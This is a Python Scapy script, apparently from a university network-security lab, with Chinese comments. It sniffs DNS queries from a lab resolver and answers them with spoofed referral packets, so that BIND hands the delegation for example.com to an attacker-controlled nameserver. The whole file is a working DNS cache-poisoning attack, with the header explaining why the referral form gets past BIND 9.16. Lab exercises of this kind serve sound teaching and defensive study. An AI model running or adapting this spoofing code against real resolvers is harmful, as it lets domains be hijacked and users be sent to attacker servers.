#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Lab13 远程实验：referral 型伪造应答
-----------------------------------
BIND 9.16 会忽略"正向应答"里的 Authority 段，只认"推荐(referral)"：
  ancount=0、nscount=1、aa=0，NS 指向攻击者的权威服务器。
这样 BIND 才会把 example.com 的委派改成 ns.attacker32.com。
"""
import sys
from scapy.all import *

IFACE = sys.argv[1] if len(sys.argv) > 1 else "br-xxxxxxxxxxxx"


def cb(pkt):
    if DNS in pkt and pkt[DNS].qd is not None and pkt[IP].src == "10.9.0.53":
        q = pkt[DNS].qd
        print("[+] query id=%d name=%s from %s:%d -> %s"
              % (pkt[DNS].id, q.qname.decode(), pkt[IP].src,
                 pkt[UDP].sport, pkt[IP].dst), flush=True)

        r = IP(src=pkt[IP].dst, dst=pkt[IP].src) / \
            UDP(sport=53, dport=pkt[UDP].sport) / \
            DNS(id=pkt[DNS].id, aa=0, qr=1, rd=0,
                qdcount=1, ancount=0, nscount=1, arcount=0,
                qd=q,
                ns=DNSRR(rrname="example.com", type="NS",
                         ttl=259200, rdata="ns.attacker32.com"))
        send(r, verbose=0)
        print("[+] referral sent: example.com NS ns.attacker32.com", flush=True)


sniff(iface=IFACE, filter="udp and src host 10.9.0.53 and dst port 53", prn=cb)
